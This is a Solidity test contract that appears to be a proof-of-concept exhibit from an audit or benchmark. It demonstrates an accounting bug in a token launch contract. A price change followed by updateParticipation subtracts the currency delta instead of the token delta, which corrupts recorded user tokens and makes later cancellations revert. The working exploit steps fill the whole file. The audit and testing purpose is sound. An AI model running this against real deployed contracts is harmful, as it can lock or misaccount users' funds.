// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_252_L10_r1 is ExhibitHarness {
    bytes32 constant P1 = "participation_one_000001";
    bytes32 constant P2 = "participation_two_000002";
    bytes32 constant P3 = "participation_three_0003";

    function _participate(bytes32 pid, uint256 tokenAmount) internal {
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(user1);
        currency.approve(address(launch), _getCurrencyAmount(testLaunchGroupId, address(currency), tokenAmount));
        launch.participate(r, sig);
        vm.stopPrank();
    }

    function _cancelCalldata(bytes32 pid) internal view returns (bytes memory) {
        CancelParticipationRequest memory r = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: pid,
            userId: testUserId,
            userAddress: user1,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        return abi.encodeWithSelector(Launch.cancelParticipation.selector, r, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // manager changes currency price between participate and update

        _setupLaunchGroup();

        // Victim/attacker is participant user1
        _victim(user1);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        // Normal state: user1 holds two participations of 1000 tokens each (price 1:1)
        _participate(P1, 1000e18);
        _participate(P2, 1000e18);

        // Probe BEFORE: a fresh legitimate cancel must succeed
        vm.prank(user1);
        bool okBefore = _probe("cancel", address(launch), _cancelCalldata(P2));
        assertTrue(okBefore, "cancel before attack failed");

        // Manager halves the token price (currency config change between participate and update)
        vm.startPrank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId, address(currency), CurrencyConfig({tokenPriceBps: 0.5e18, isEnabled: true})
        );
        vm.stopPrank();

        // Attack: user1 updates P1, raising token amount 1000 -> 1500 tokens.
        // newCurrencyAmount = 750e18 < prevCurrencyAmount = 1000e18, so refund branch runs and
        // subtracts the CURRENCY delta (250e18) from userTokens instead of the TOKEN delta.
        UpdateParticipationRequest memory u = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: P1,
            newLaunchParticipationId: P3,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1500e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(u));
        vm.prank(user1);
        launch.updateParticipation(u, sig);

        // Accounting corrupted: recorded user tokens = 1000e18 - 250e18 = 750e18,
        // while the live participation holds 1500e18 tokens.
        uint256 recorded = launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId);
        assertEq(recorded, 750e18, "userTokens not corrupted by currency delta");
        assertEq(launch.getParticipationInfo(P3).tokenAmount, 1500e18, "participation token amount");

        // Probe AFTER: a fresh legitimate cancel (of the new participation) now reverts
        // because userTokenAmount (750e18) - info.tokenAmount (1500e18) underflows.
        vm.prank(user1);
        bool okAfter = _probe("cancel", address(launch), _cancelCalldata(P3));
        assertFalse(okAfter, "cancel still succeeded after corrupted accounting");
    }
}
